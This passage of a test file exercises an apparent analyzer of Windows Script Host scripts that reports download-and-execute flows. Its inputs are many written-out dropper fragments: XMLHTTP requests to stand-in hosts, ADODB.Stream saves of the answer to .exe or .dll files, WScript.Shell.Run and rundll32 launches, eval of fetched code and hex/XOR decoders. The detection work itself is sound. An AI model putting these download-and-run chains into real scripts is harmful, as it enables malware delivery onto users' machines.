  assert.equal(SE.upcase('a\u00dfk\u212a\u00e9'), 'A\u00dfK\u212a\u00c9');
});

test('files: a rename by Name, a folder deleted, moved or copied, and a path that cannot be told apart from a file\'s', () => {
  const head = XHR + SH + "var f = new ActiveXObject('Scripting.FileSystemObject');\n" + SAVE('C:\\\\t\\\\a.exe');
  const said = (t) => run(head + t).said;
  const A = 'the answer to GET http://dl.example.invalid/next ';
  const at = (p) => [A + 'is saved to ' + p + '; the script then starts ' + p + ' (WScript.Shell.Run)'];
  assert.deepEqual(said("f.GetFile('C:\\\\t\\\\a.exe').Name = 'b.txt'; sh.Run('C:\\\\t\\\\a.exe');"), []);
  assert.deepEqual(said("var g = f.GetFile('C:\\\\t\\\\a.exe'); g.Name = 'b.exe'; sh.Run('C:\\\\t\\\\b.exe');"), at('C:\\t\\b.exe'));
  for (const t of ["f.DeleteFolder('C:\\\\T');", "f.DeleteFolder('C:\\\\*');", "f.GetFolder('C:\\\\t').Delete();", "f.MoveFolder('C:\\\\t', 'C:\\\\u');", "f.GetFolder('C:\\\\t').Name = 'v';"]) {
    assert.deepEqual(said(t + " sh.Run('C:\\\\t\\\\a.exe');"), [], t);
  }
  assert.deepEqual(said("f.MoveFolder('C:\\\\t', 'C:\\\\u\\\\'); sh.Run('C:\\\\u\\\\t\\\\a.exe');"), at('C:\\u\\t\\a.exe'));
  assert.deepEqual(said("f.CopyFolder('C:\\\\t', 'C:\\\\u'); sh.Run('C:\\\\u\\\\a.exe');"), at('C:\\u\\a.exe'));
  // Deleted or written by a path not known: the file may be gone, or
  // another; on the path where it is not, as written. By a path whose
  // name differs, it is not that file.
  for (const t of ["f.DeleteFile(WScript.Arguments(0));", "f.DeleteFile('C:\\\\t\\\\' + WScript.Arguments(0));", "var t = f.CreateTextFile(WScript.Arguments(0), true); t.Write('x'); t.Close();",
    "f.DeleteFile(sh.ExpandEnvironmentStrings('%TEMP%') + '\\\\b.exe');"]) {
    assert.deepEqual(said(t + " sh.Run('C:\\\\t\\\\a.exe');"), at('C:\\t\\a.exe'), t);
  }
});

// ── Host objects as their documentation has them ─────────────────────────

test('ADODB.Stream: a write at a place overwrites, a read reads from the place and as much as asked, SetEOS ends it, Close empties it', () => {
  const st = "var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 2; s.Charset = 'us-ascii';\n";
  const layer = (t) => { const r = run(st + t).r; return r.layers.map(l => l.text || l.code); };
  assert.deepEqual(layer("s.WriteText('WScript.Echo(1111);'); s.Position = 0; s.WriteText('WScript.Echo(2);//'); s.Position = 0; eval(s.ReadText());"), ['WScript.Echo(2);//;']);
  assert.deepEqual(layer("s.WriteText('var marker = 1;'); eval(s.ReadText());"), ['']);
  assert.deepEqual(layer("s.WriteText('WScript.Echo(1);WScript.Echo(2);'); s.Position = 0; eval(s.ReadText(15));"), ['WScript.Echo(1)']);
  assert.deepEqual(layer("s.WriteText('WScript.Echo(1);WScript.Echo(2);'); s.Position = 16; s.SetEOS(); s.Position = 0; eval(s.ReadText());"), ['WScript.Echo(1);']);
  // Ended at a place not known: what it holds is not known; an answer
  // cut there is a part of it, decoded by the script.
  assert.deepEqual(layer("s.WriteText('WScript.Echo(1);'); s.Position = WScript.Arguments.length; s.SetEOS(); s.Position = 0; eval(s.ReadText());"), []);
  assert.deepEqual(run(XHR + "var b = new ActiveXObject('ADODB.Stream'); b.Open(); b.Type = 1; b.Write(x.responseBody); b.Position = b.Size - 2; b.SetEOS(); b.SaveToFile('C:\\\\t\\\\a.exe', 2); new ActiveXObject('WScript.Shell').Run('C:\\\\t\\\\a.exe');").said,
    ['the answer to GET http://dl.example.invalid/next is decoded by this script and saved to C:\\t\\a.exe; the script then starts C:\\t\\a.exe (WScript.Shell.Run)']);
  assert.deepEqual(layer("s.WriteText('WScript.Echo(1);'); s.Close(); s.Open(); s.Type = 2; s.Charset = 'us-ascii'; s.WriteText('WScript.Echo(2);'); s.Position = 0; eval(s.ReadText());"), ['WScript.Echo(2);']);
});

test('ADODB.Stream: an answer cut off before it is saved is not saved; the wrong kind of data, or Open twice, is not judged', () => {
  assert.deepEqual(run(XHR + "var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(x.responseBody); s.Position = 0; s.SetEOS(); s.SaveToFile('C:\\\\t\\\\a.exe', 2);" + SH + "sh.Run('C:\\\\t\\\\a.exe');").said, []);
  // Write on a text stream (the default Type), Open twice: the object
  // throws, but whether it does is not decided from what the model holds
  // of its state (one it did not see set may be other): the flow behind
  // it is followed, and said.
  const saved = ['the answer to GET http://dl.example.invalid/next is saved to C:\\t\\a.exe; the script then starts C:\\t\\a.exe (WScript.Shell.Run)'];
  assert.deepEqual(run(XHR + "var s = new ActiveXObject('ADODB.Stream'); s.Open(); try { s.Write(x.responseBody); s.SaveToFile('C:\\\\t\\\\a.exe', 2); } catch (e) {}" + SH + "sh.Run('C:\\\\t\\\\a.exe');").said, saved);
  assert.deepEqual(run(XHR + "var s = new ActiveXObject('ADODB.Stream'); s.Type = 1; s.Open(); try { s.Open(); s.Write(x.responseBody); s.SaveToFile('C:\\\\t\\\\a.exe', 2); } catch (e) {}" + SH + "sh.Run('C:\\\\t\\\\a.exe');").said, saved);
  // CopyTo from the end of what a stream holds copies nothing.
  assert.deepEqual(run(XHR + "var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(x.responseBody); var d = new ActiveXObject('ADODB.Stream'); d.Open(); d.Type = 1; s.CopyTo(d); d.SaveToFile('C:\\\\t\\\\a.exe', 2);" + SH + "sh.Run('C:\\\\t\\\\a.exe');").said, []);
  // Without 2, a file there already is not written over: whether one is
  // there is not judged, the save is followed.
  const own = "var t = new ActiveXObject('Scripting.FileSystemObject').CreateTextFile('C:\\\\t\\\\a.cmd', true); t.Write('echo hi'); t.Close();\n";
  assert.deepEqual(run(XHR + own + "var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(x.responseBody); try { s.SaveToFile('C:\\\\t\\\\a.cmd'); } catch (e) {}" + SH + "sh.Run('C:\\\\t\\\\a.cmd');").said,
    ['the answer to GET http://dl.example.invalid/next is saved to C:\\t\\a.cmd; the script then starts C:\\t\\a.cmd (WScript.Shell.Run)']);
});

test('requests: an asynchronous one is not answered at send; a wait for it is; WinHttp has no onreadystatechange; abort leaves no answer', () => {
  const asy = "var x = new ActiveXObject('MSXML2.XMLHTTP'); x.open('GET', 'http://a.example.invalid/x', true);";
  assert.deepEqual(run(asy + " x.send(); eval(x.responseText);").said, []);
  assert.deepEqual(run(asy + " x.onreadystatechange = function () { if (x.readyState == 4) eval(x.responseText); }; x.send(); WScript.Quit();").said, []);
  assert.deepEqual(run(asy + " x.send(); while (x.readyState != 4) WScript.Sleep(100); eval(x.responseText);").said, ['the answer to GET http://a.example.invalid/x is run as code (eval)']);
  // (True where it has come within the wait.)
  assert.deepEqual(run(asy + " x.send(); WScript.Sleep(5000); eval(x.responseText);").said, ['the answer to GET http://a.example.invalid/x is run as code (eval)']);
  assert.deepEqual(run("var w = new ActiveXObject('WinHttp.WinHttpRequest.5.1'); w.Open('GET', 'http://a.example.invalid/x', false); w.onreadystatechange = function () { eval(w.ResponseText); }; w.Send();").said, []);
  assert.deepEqual(run(XHR + "x.abort(); eval(x.responseText);").said, []);
  // ServerXMLHTTP, as WinHttp, opens synchronous unless told; whether a
  // request is asynchronous not known, its answer may be there.
  assert.deepEqual(run("var x = new ActiveXObject('MSXML2.ServerXMLHTTP.6.0'); x.open('GET', 'http://a.example.invalid/x'); x.send(); eval(x.responseText);").said, ['the answer to GET http://a.example.invalid/x is run as code (eval)']);
  assert.deepEqual(run("var x = new ActiveXObject('MSXML2.XMLHTTP'); x.open('GET', 'http://a.example.invalid/x'); x.send(); eval(x.responseText);").said, []);
  assert.deepEqual(run("var x = new ActiveXObject('MSXML2.XMLHTTP'); x.open('GET', 'http://a.example.invalid/x', WScript.Arguments.length > 0); x.send(); eval(x.responseText);").said, ['the answer to GET http://a.example.invalid/x is run as code (eval)']);
});

test('WScript.Quit inside a try: the evaluation goes on past it too', () => {
  // (The engine ends the script there; the evaluation follows what comes
  // after, and says it.)
  const { r, said } = run("try { WScript.Quit(); } catch (e) {}\n" + XHR + 'eval(x.responseText);');
  assert.equal(r.effects.length, 1);
  assert.deepEqual(said, ['the answer to GET http://dl.example.invalid/next is run as code (eval)']);
});

// ── Caps ──────────────────────────────────────────────────────────────────

test('caps: a cheap call of one kind does not spend what a request needs; past a cap a flow is still said, and the cut is', async () => {
  const tail = XHR + 'eval(x.responseText);';
  const fso = "var f = new ActiveXObject('Scripting.FileSystemObject');";
  for (const head of [fso + ' for (var i = 0; i < 1100; i++) f.GetTempName();', fso + " for (var i = 0; i < 1100; i++) f.GetFile('C:\\\\t\\\\' + i).Path;",
    "var sh = new ActiveXObject('WScript.Shell'); for (var i = 0; i < 70; i++) sh.ExpandEnvironmentStrings('%V' + i + '%');",
    "var sh = new ActiveXObject('WScript.Shell'); for (var i = 0; i < 130; i++) sh.RegWrite('HKCU\\\\Software\\\\K\\\\v' + i, 'x');"]) {
    assert.deepEqual(run(head + '\n' + tail).said, ['the answer to GET http://dl.example.invalid/next is run as code (eval)'], head);
  }
  const reqs = "var y = new ActiveXObject('MSXML2.XMLHTTP'); for (var i = 0; i < 70; i++) { y.open('GET', 'http://c' + i + '.example.invalid/', false); y.send(); }\n";
  assert.deepEqual(run(reqs + tail).said, ['an answer that is not listed is run as code (eval)']);
  const files = fso + " for (var i = 0; i < 260; i++) { var t = f.CreateTextFile('C:\\\\t\\\\d' + i + '.txt', true); t.Close(); }\n";
  assert.deepEqual(run(files + XHR + SAVE('C:\\\\t\\\\a.exe') + SH + "sh.Run('C:\\\\t\\\\a.exe');").said, ['the answer to GET http://dl.example.invalid/next is saved to C:\\t\\a.exe; the script then starts C:\\t\\a.exe (WScript.Shell.Run)']);
  // Past the files followed, a path the script saved is still linked by
  // its text: a start of it is said; one of another program is not.
  const past = XHR + SH + "for (var j = 0; j < 260; j++) { var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(x.responseBody); s.SaveToFile('C:\\\\t\\\\g' + j + '.exe', 2); }\n";
  assert.deepEqual(run(past + "sh.Run('C:\\\\t\\\\g259.exe');").said, ['the answer to GET http://dl.example.invalid/next is saved to a file that is not listed; the script then starts C:\\t\\g259.exe (WScript.Shell.Run)']);
  assert.deepEqual(run(past + "sh.Run('notepad.exe');").said, []);
  assert.deepEqual(run(past + "if (WScript.Arguments.length) { var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(x.responseBody); s.SaveToFile('C:\\\\t\\\\z.exe', 2); } else sh.Run('C:\\\\t\\\\z.exe');").said, []);
  // The cut is a part not read, and a fact.
  const all = await scan(reqs + tail);
  assert.ok(all.some(x => x && x._incomplete && /listed only part/.test(x._incomplete.what)));
  const b = all.find(x => x && x.encoding === 'script-behaviour')._behaviour;
  assert.match(b.evaluation.cut, /answers needed, not listed one by one/);
  // A value made of more places than are followed keeps the answer.
  for (const v of ["sh.ExpandEnvironmentStrings('%V' + i + '%')", "sh.RegRead('HKCU\\\\K\\\\v' + i)"]) {
    assert.deepEqual(run(XHR + SH + 'var v = ""; for (var i = 0; i < 12; i++) v += ' + v + '; eval(v + x.responseText);').said, ['the answer to GET http://dl.example.invalid/next is run as code (eval)'], v);
  }
  // Statements past their cap are counted in the cut.
  const five = "var a = ['a', 'b', 'c', 'd', 'e', 'f']; for (var i = 0; i < 6; i++) { var y = new ActiveXObject('MSXML2.XMLHTTP'); y.open('GET', 'http://' + a[i] + '.example.invalid/', false); y.send(); eval(y.responseText); }";
  const b5 = (await scan(five)).find(x => x && x.encoding === 'script-behaviour')._behaviour;
  assert.equal(b5.statements.length, 4);
  assert.match(b5.evaluation.cut, /2 download-and-run statements not listed/);
});

test('caps: one call made again and again does not use up the room the texts have', () => {
  const v = 'v'.repeat(2000);
  const src = "var sh = new ActiveXObject('WScript.Shell'); for (var i = 0; i < 200; i++) sh.RegWrite('HKCU\\\\Software\\\\K\\\\x', '" + v + "');\n"
    + "var x = new ActiveXObject('MSXML2.XMLHTTP'); x.open('GET', 'http://dl.example.invalid/" + 'a'.repeat(200) + "/stage2.bin', false); x.send(); eval(x.responseText);";
  assert.match(run(src).said[0], /\/stage2\.bin is run as code/);
});

// ── Memory ────────────────────────────────────────────────────────────────

test('memory: what the files hold is charged to the budget, kept up to a cap, and no write copies what was written before', () => {
  const big = "var c = '0123456789abcdef'; while (c.length < 65536) c += c;\n";
  const src = big + "var f = new ActiveXObject('Scripting.FileSystemObject'); for (var i = 0; i < 200; i++) { var t = f.CreateTextFile('C:\\\\t\\\\f' + i + '.txt', true); t.Write(c); t.Close(); }";
  const { r, b } = run(src);
  // (What the model's evaluation held at its end, on its own budget:
  // the file's holds what the first evaluation left.)
  assert.ok(r.model.mem >= 4 * 1024 * 1024, String(r.model.mem));
  assert.ok(b.mem < r.model.mem, String(b.mem));
  assert.ok(r.worldMore.fileText > 0, JSON.stringify(r.worldMore));
  // Many small writes to one file: steps, not time, bound them.
  const t0 = Date.now();
  const tiny = run("var f = new ActiveXObject('Scripting.FileSystemObject').CreateTextFile('C:\\\\t\\\\g.txt', true); for (var i = 0; i < 100000; i++) f.Write('a'); f.Close(); var t = new ActiveXObject('Scripting.FileSystemObject').OpenTextFile('C:\\\\t\\\\g.txt').ReadAll(); eval('var n = ' + t.length);");
  assert.ok(Date.now() - t0 < 3000);
  assert.equal(tiny.r.stopped, null);
  assert.deepEqual(tiny.r.layers.map(l => l.text || l.code), ['var n = 100000']);
});

// ── Forms of names ────────────────────────────────────────────────────────

test('names: a versioned ProgID, eval as a value (`(0, eval)`, `this["eval"]`)', () => {
  assert.equal(run(XHR + "new ActiveXObject('WScript.Shell.1').Run(x.responseText);").said[0], 'the answer to GET http://dl.example.invalid/next is run as a command (WScript.Shell.Run)');
  assert.equal(run("var x = new ActiveXObject('MSXML2.XMLHTTP.6.0'); x.open('GET', 'http://dl.example.invalid/next', false); x.send(); eval(x.responseText);").said.length, 1);
  assert.equal(run(XHR + '(0, eval)(x.responseText);').said[0], 'the answer to GET http://dl.example.invalid/next is run as code (eval)');
  assert.equal(run(XHR + 'this["eval"](x.responseText);').said[0], 'the answer to GET http://dl.example.invalid/next is run as code (eval)');
  // (`eval` as a value is the second evaluation's: it runs where the
  // first reads `eval` so, and adds the layer.)
  assert.deepEqual(modelLayers('var r = (0, eval)("1 + 1"); var t = typeof eval;'), ['1 + 1']);
  assert.deepEqual(run('var r = (0, eval)("1 + 1");').r.layers.map(l => l.text || l.code), ['1 + 1']);
});

test('a program that is one of a few paths is shown as it is known; the file it is handed is named', () => {
  const src = XHR + SAVE('C:\\\\t\\\\a.dll') + SH
    + "var f = new ActiveXObject('Scripting.FileSystemObject'); var p = WScript.Arguments.length ? sh.ExpandEnvironmentStrings('%SystemRoot%\\\\SysWOW64\\\\rundll32.exe') : sh.ExpandEnvironmentStrings('%SystemRoot%\\\\system32\\\\rundll32.exe');\n"
    + "sh.Run(p + ' ' + f.GetFile('C:\\\\t\\\\a.dll').ShortPath + ',Start');";
  const said = run(src).said;
  assert.equal(said.length, 1);
  assert.match(said[0], /^the answer to GET http:\/\/dl\.example\.invalid\/next is saved to C:\\t\\a\.dll; the script then starts .* with a command line that contains that path: /);
});

test('hostile: long command lines, wildcards and versioned names take time in proportion', () => {
  const t0 = Date.now();
  // A long command line naming many files kept: each file looked at is
  // a step, the line's length work.
  const many0 = XHR + "var f = new ActiveXObject('Scripting.FileSystemObject'); var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(x.responseBody);"
    + " for (var i = 0; i < 250; i++) s.SaveToFile('C:\\\\t\\\\' + new Array(60).join('a') + i, 2); var l = 'cmd /c ' + new Array(4000).join('\"a\" & b | ');"
    + " for (var j = 0; j < 20000; j++) new ActiveXObject('WScript.Shell').Run(l);";
  const big = run(many0);
  assert.ok(big.r.stopped === null || /budget/.test(String(big.r.stopped)), String(big.r.stopped));
  // A wildcard of stars against long names.
  const many = "var f = new ActiveXObject('Scripting.FileSystemObject'); var n = new Array(500).join('a'); for (var i = 0; i < 200; i++) { var t = f.CreateTextFile('C:\\\\t\\\\' + n + i, true); t.Close(); } f.DeleteFile('C:\\\\t\\\\' + new Array(200).join('*a') + 'b');";
  const { r } = run(many);
  assert.ok(r.effects.length > 0);
  // Deletes and writes at paths not known, with many files kept: each
  // file looked at is a step, and the steps stop it.
  const vague = run("var f = new ActiveXObject('Scripting.FileSystemObject'); var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(WScript.Arguments(0));"
    + " for (var i = 0; i < 300; i++) s.SaveToFile('C:\\\\t\\\\' + i + WScript.Arguments(1), 2); for (var i = 0; i < 300; i++) { var t = f.CreateTextFile('C:\\\\t\\\\k' + i, true); t.Close(); }"
    + " for (var j = 0; j < 100000; j++) { f.DeleteFile(WScript.Arguments(j)); s.SaveToFile(WScript.Arguments(j), 2); }");
  // (The loop is cut short: what it wrote is not known, the files kept
  // too, and the evaluation goes on after it as it would without the
  // model, or the steps stop it.)
  assert.ok(vague.r.model.counts.loopsCut > 0 || /budget/.test(String(vague.r.model.stopped)), String(vague.r.model.stopped));
  // A ProgID with a long tail of versions.
  run("var o = new ActiveXObject('WScript.Shell' + new Array(20000).join('.0')); o.Run('x');");
  assert.ok(Date.now() - t0 < 4000, String(Date.now() - t0));
});

// ── What a call not followed may have reached; text made from a number; ──
// ── files past the cap; the marks of a path's key ──────────────────────────


test('a read of a host object\'s state, or a member of null, never ends the evaluation, whatever reached the object before', () => {
  const OPEN = "var x = new ActiveXObject('MSXML2.XMLHTTP'); x.open('GET', 'http://dl.example.invalid/next', false);\n";
  for (const t of [
    // (A request sent through a name not known, an object or array read
    // at a key not known, code not known, an object's own method.)
    OPEN + "var m = WScript.Arguments.length ? 'send' : 'abort'; x[m](); if (x.status == 200) { " + STAGE + ' }',
    OPEN + 'var o = { r: x }; o[WScript.Arguments(0)].send(); if (x.status == 200) { ' + STAGE + ' }',
    OPEN + 'var a = [x]; a[WScript.Arguments.length].send(); if (x.status == 200) { ' + STAGE + ' }',
    OPEN + 'eval(WScript.Arguments(0)); if (x.status == 200) { ' + STAGE + ' }',
    OPEN + 'var m = WScript.Arguments(0); x[m](); if (x.readyState == 4) { ' + STAGE + ' }',
    OPEN + 'var m = WScript.Arguments(0); x[m](); if (x.readyState != 4) WScript.Quit(); ' + STAGE,
    // (A stream opened through a name not known: Write does not throw for certain.)
    "var s = new ActiveXObject('ADODB.Stream'); var m = WScript.Arguments(0); s[m](); s.Type = 1; s.Write(1); " + STAGE,
    // (An object handed to a call not followed, or code not known: what
    // it holds may have been written.)
    'var u = WScript.Arguments(0); var o = {}; u(o); o.a.b(); ' + STAGE,
    'var o = {}; eval(WScript.Arguments(0)); o.a.b(); ' + STAGE,
    "var o = {}; new ActiveXObject('WScript.Shell').Foo(o); o.a.b(); " + STAGE,
    'var o = {}; [1].findLast(function () { o.a = { b: function () { } }; }); o.a.b(); ' + STAGE,
    // (With nothing the model did not follow on the way: the same. What
    // the model holds of a value or of a host object's state never ends
    // the evaluation nor decides a condition, `main`'s course.)
    'var o = null; o.b(); ' + STAGE,
    "var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Write('text'); " + STAGE,
    OPEN + 'if (x.readyState == 4) { ' + STAGE + ' }',
    OPEN + 'x.send(); if (x.readyState != 4) { ' + STAGE + ' }',
    "var s = new ActiveXObject('ADODB.Stream'); with (s) { Type = 1; } s.Open(); s.Write('text'); " + STAGE,
  ]) assert.deepEqual(layersOf(t), ['var u = "http://marker.example.invalid/stage";'], t);
});

test('only text carries the answer\'s content: a number or a boolean made into text, by any function or operator, only depends on it', async () => {
  const T = 'x.responseText';
  for (const v of [
    'String(parseInt(T))', 'escape(Number(T))', 'encodeURIComponent(T - 0)', 'decodeURI(parseInt(T))', '"x".concat(+T)', '"x".replace("x", +T)',
    'String(Math.abs(+T))', 'String(Math.max(parseInt(T), T.length))', '[parseInt(T)].join("")', '[parseInt(T)].toString()', '"abc".slice(parseInt(T))',
    '"abc".substr(parseInt(T))', '"x".repeat(parseInt(T))', 'new Array(3).join(parseInt(T))', 'String(T.charCodeAt(0))', 'String(T.codePointAt(0))',
    '/a/.exec(T).index + ""', 'String(T == "x")', 'String(parseInt(T)).concat("")', '"x".concat(parseInt(T), "y")',
    // (Text known to be empty, whatever the answer: nothing.)
    'T.substr(0, 0) + "WScript.Echo(1)"', 'T.slice(5, 2) + "WScript.Echo(1)"', 'T.substring(3, 3)', 'T.repeat(0)',
  ]) {
    const e = v.replace(/T/g, T);
    assert.deepEqual(run(XHR + 'eval(' + e + ');').said, [], e);
    assert.deepEqual(run(XHR + SH + "sh.Run('ping -n ' + " + e + " + ' 127.0.0.1');").said, [], e);
  }
  // The character functions: a number is a character's code, the text
  // made from it the answer's content, decoded (hex pairs, codes and
  // arithmetic).
  const A = 'the answer to GET http://dl.example.invalid/next is decoded by this script and run as code (eval)';
  assert.deepEqual(run(XHR + 'var t = x.responseText, o = ""; for (var i = 0; i < t.length; i += 2) o += String.fromCharCode(parseInt(t.substr(i, 2), 16)); eval(o);').said, [A]);
  assert.deepEqual(run(XHR + 'eval(String.fromCharCode(x.responseText.charCodeAt(0) ^ 42));').said, [A]);
  assert.deepEqual(run(XHR + 'eval(String.fromCharCode(Math.floor(x.responseText.charCodeAt(0) / 2)));').said, [A]);
  // (Text of the answer cut at a place a number gives: its content.)
  assert.deepEqual(run(XHR + 'eval(x.responseText.slice(parseInt(x.responseText)));').said, [A]);
  // A version logged, a wait taken from the answer: no row.
  for (const t of ["var v = x.responseText; new ActiveXObject('WScript.Shell').Run('cmd /c echo New version ' + String(parseInt(v)) + ' available >> C:\\\\ProgramData\\\\App\\\\update.log', 0, true);",
    "new ActiveXObject('WScript.Shell').Run('ping -n ' + String(Math.min(parseInt(x.responseText), 30)) + ' 127.0.0.1 > nul', 0, true);"]) {
    const f = evalFinding(await scan(XHR + t));
    assert.ok(!f || !f.iocs.some(i => i.type === PATTERN), t);
  }
});

test('a function handed to a call the model does not run itself is not run: what it would write is not followed, as without the model', () => {
  // (A callback the engine may run (a member the model does not have, a
  // host call, a conversion a built-in takes) may undo a flow: the flow
  // is followed and said all the same. Making what it may write not
  // known cost a string table that replaces itself on its first call,
  // inside such a callback, every layer: see the lazy decoders below.)
  const C = "var c = x.responseText; ";
  for (const t of [
    '[1].findLast(function () { c = "calc.exe"; return true; });', '[2, 1].sort(function (a, b) { c = "calc.exe"; return a - b; });',
    'var u = WScript.Arguments(0); u(function () { c = "calc.exe"; });', 'sh.Foo(function () { c = "calc.exe"; });', '"abc".zz(function () { c = "calc.exe"; });',
    'Math.cbrt({ valueOf: function () { c = "calc.exe"; return 1; } });', 'new Date({ valueOf: function () { c = "calc.exe"; return 1; } });',
    '(5).toPrecision({ valueOf: function () { c = "calc.exe"; return 1; } });', 'JSON.parse("1", function (k, v) { c = "calc.exe"; return v; });',
    // (One that does more than assign names: run, its writes not known.)
    '[1].findLast(function () { var o = {}; o.k = 1; c = "calc.exe"; return true; });',
  ]) assert.deepEqual(run(XHR + SH + C + t + ' sh.Run(c);').said, ['the answer to GET http://dl.example.invalid/next is run as a command (WScript.Shell.Run)'], t);
  // What it does itself is in a function nothing was seen to call: listed
  // as such, and no statement.
  const u = run(XHR + SH + 'var u = WScript.Arguments(0); u(function () { sh.Run(x.responseText); });');
  assert.deepEqual(u.said, []);
  assert.equal(u.r.effects.find(e => e.kind === 'exec').when, 'uncalled');
  // A comparator, a callback the model runs itself: as it runs.
  assert.deepEqual(run(XHR + SH + 'var c = "calc.exe"; [1, 2].forEach(function () { c = x.responseText; }); sh.Run(c);').said, ['the answer to GET http://dl.example.invalid/next is run as a command (WScript.Shell.Run)']);
});

test('files past the cap keep which answers they hold, a few, or one that is not listed; their paths are found in a command line', () => {
  const REQ = "function req(u) { var y = new ActiveXObject('MSXML2.XMLHTTP'); y.open('GET', u, false); y.send(); return y; }\n"
    + "function save(p, r) { var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 1; s.Write(r.responseBody); s.SaveToFile(p, 2); s.Close(); }\n" + SH
    + "var a = req('http://a.example.invalid/a'), b = req('http://b.example.invalid/b');\nfor (var j = 0; j < 260; j++) save('C:\\\\t\\\\g' + j + '.bin', a);\n";
  const said = run(REQ + "save('C:\\\\t\\\\p.exe', a); save('C:\\\\t\\\\q.exe', b); sh.Run('C:\\\\t\\\\p.exe');").said;
  assert.deepEqual(said, ['the answer to GET http://a.example.invalid/a is saved to a file that is not listed; the script then starts C:\\t\\p.exe (WScript.Shell.Run)']);
  assert.deepEqual(run(REQ + "save('C:\\\\t\\\\q.exe', b); sh.Run('C:\\\\t\\\\g259.bin');").said, ['the answer to GET http://a.example.invalid/a is saved to a file that is not listed; the script then starts C:\\t\\g259.bin (WScript.Shell.Run)']);
  assert.deepEqual(run(REQ + "save('C:\\\\t\\\\p.dll', a); save('C:\\\\t\\\\q.dll', b); sh.Run('rundll32 C:\\\\t\\\\p.dll,Main');").said,
    ['the answer to GET http://a.example.invalid/a is saved to a file that is not listed; the script then starts rundll32 with a command line that contains that path: rundll32 C:\\t\\p.dll,Main (WScript.Shell.Run)']);
  // One that holds more answers than are kept: one that is not listed.
  const five = "var s = new ActiveXObject('ADODB.Stream'); s.Open(); s.Type = 2; for (var k = 0; k < 5; k++) s.WriteText(req('http://h' + k + '.example.invalid/').responseText); s.SaveToFile('C:\\\\t\\\\m.exe', 2); s.Close(); sh.Run('C:\\\\t\\\\m.exe');";
  assert.deepEqual(run(REQ + five).said, ['an answer that is not listed is saved to a file that is not listed; the script then starts C:\\t\\m.exe (WScript.Shell.Run)']);
});

test('a path\'s key: text the script writes never reads as a part not known; the saved path is shown escaped in the sentence', () => {
  const N = "var n = new ActiveXObject('MSXML2.XMLHTTP'); n.open('GET', 'http://n.example.invalid/n', false); n.send();\n";
  for (const t of [
    SAVE('C:\\\\t\\\\\\u0000n2\\u0000.exe') + SH + "sh.Run('C:\\\\t\\\\' + n.responseText + '.exe');",
    SAVE('C:\\\\t\\\\\\u0000#1\\u0000.exe') + SH + "var r = WScript.Arguments(0); sh.Run('C:\\\\t\\\\' + r + '.exe');",
    SAVE('C:\\\\t\\\\\\u0001n2\\u0002.exe') + SH + "sh.Run('C:\\\\t\\\\' + n.responseText + '.exe');",
    SAVE('C:\\\\t\\\\\\u0003' + '0.exe') + SH + "sh.Run('C:\\\\t\\\\\\u0000.exe');",
  ]) assert.ok(!run(N + XHR + t).said.some(s => /saved to/.test(s)), t);
  // A control character in a saved path: escaped, as in the line.
  assert.deepEqual(run(XHR + SAVE('C:\\\\t\\\\a\\nb.exe') + SH + "sh.Run('C:\\\\t\\\\a\\nb.exe');").said,
    ['the answer to GET http://dl.example.invalid/next is saved to C:\\t\\a\\x0ab.exe; the script then starts C:\\t\\a\\x0ab.exe (WScript.Shell.Run)']);
});

test('values: NaN and Infinity are numbers; a regular expression\'s inherited members are not its flags; a string known in part is a string', () => {
  // (In the model's own evaluation: the first answers as it does without
  // the model, and its layer stands.)
  const layersOf = modelLayers;
  const typeOf = (e) => layersOf('eval("x=" + typeof (' + e + '));');
  assert.deepEqual(typeOf('NaN'), ['x=number']);
  assert.deepEqual(layersOf('eval("x=" + typeof NaN + typeof Infinity);'), ['x=numbernumber']);
  assert.deepEqual(typeOf('WScript.Arguments(0) + "a"'), ['x=string']);
  assert.deepEqual(typeOf("new ActiveXObject('WScript.Shell').ExpandEnvironmentStrings('%TEMP%') + '\\\\a.exe'"), ['x=string']);
  for (const k of ['valueOf', 'hasOwnProperty', 'toString', 'isPrototypeOf', 'constructor', '__proto__']) assert.notDeepEqual(layersOf('eval("x=" + /x/.' + k + ');'), ['x=false'], k);
  assert.deepEqual(layersOf('eval("x=" + /x/g.global + /x/.ignoreCase);'), ['x=truefalse']);
  // (So a check of them steers nothing it should not.)
  assert.deepEqual(run(XHR + 'if (typeof NaN != "number") eval(x.responseText);').said, []);
  assert.deepEqual(run(XHR + SH + "var p = sh.ExpandEnvironmentStrings('%TEMP%') + '\\\\a.exe'; if (typeof p != 'string') WScript.Quit();" + SAVE("' + p + '") + 'sh.Run(p);').said.length, 1);
});

// ── Shapes that lost a layer while the model steered the evaluation ───────
// Each held a layer the evaluation finds without the model (a member of
// null taken for a certain end, a host object's or a file's state taken
// for certain, a callback handed to a call not followed run as an arm
// that unknows what it may write). The model observes the evaluation: it
// does not end it, stop an arm, or make unknown what is known without it.
// The payload is a marker: a variable and an echo.

const MARK = 'var u = "http://marker.example.invalid/stage"; var w = new ActiveXObject("WScript.Shell"); w.Run("cmd /c echo " + u);';
const MARK_CODES = 'eval(String.fromCharCode(' + Array.from(MARK).map(c => c.charCodeAt(0)).join(',') + '));';
const MARK_HEX = JSON.stringify(Array.from(MARK).map(c => (c.charCodeAt(0) ^ 7).toString(16).padStart(2, '0')).join(''));
const DEC = 'function dec(s) { var r = ""; for (var j = 0; j < s.length; j += 2) r += String.fromCharCode(parseInt(s.substr(j, 2), 16) ^ 7); return r; }\n';
// (A string table that replaces itself on its first call, and its
// decoder: the shape javascript-obfuscator writes.)
const LAZY = 'var _t = function () { var a = [' + MARK_HEX + ', "click"]; _t = function () { return a; }; return _t(); };\n'
  + 'var _d = function (i) { var s = _t()[i], r = ""; for (var j = 0; j < s.length; j += 2) r += String.fromCharCode(parseInt(s.substr(j, 2), 16) ^ 7); return r; };\n';
const REQ_OPEN = 'var x = new ActiveXObject("MSXML2.XMLHTTP"); x.open("GET", "http://a.example.invalid/x", false);\n';
